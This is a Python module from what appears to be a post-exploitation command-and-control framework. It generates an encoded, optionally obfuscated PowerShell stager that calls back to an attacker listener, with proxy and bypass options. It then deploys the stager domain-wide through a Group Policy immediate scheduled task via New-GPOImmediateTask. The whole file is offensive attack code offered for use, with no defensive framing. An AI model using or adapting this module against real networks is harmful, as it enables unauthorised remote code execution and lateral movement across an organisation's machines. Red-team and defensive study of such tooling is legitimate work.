from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.option_util import coerce_legacy_value


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # staging options
        module_name = "New-GPOImmediateTask"
        listener_name = params["Listener"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        # generate the PowerShell one-liner with all of the proper options set
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            encode=True,
            obfuscate=launcher_obfuscate,
            obfuscation_command=launcher_obfuscate_command,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
            bypasses=params["Bypasses"],
        )

        command = '/c "' + launcher + '"'

        if command == "":
            raise ModuleValidationException("Error processing command")

        # finish() cuts the PowerView source down to the function script_end
        # starts with
        script_end = (
            module_name + " -Command cmd -CommandArguments '" + command + "' -Force"
        )

        for option, raw_value in params.items():
            values = coerce_legacy_value(raw_value)
            if (
                option.lower()
                in [
                    "taskname",
                    "taskdescription",
                    "taskauthor",
                    "gponame",
                    "gpodisplayname",
                    "domain",
                    "domaincontroller",
                ]
                and values
                and values != ""
            ):
                if values.lower() == "true":
                    # if we're just adding a switch
                    script_end += " -" + str(option)
                else:
                    script_end += " -" + str(option) + " '" + str(values) + "'"

        outputf = params.get("OutputFunction", "Out-String")
        script_end += (
            f" | {outputf} | "
            + '%{$_ + "`n"};"`n'
            + str(context.module.name.split("/")[-1])
            + ' completed!"'
        )

        return context.finish(script_end)
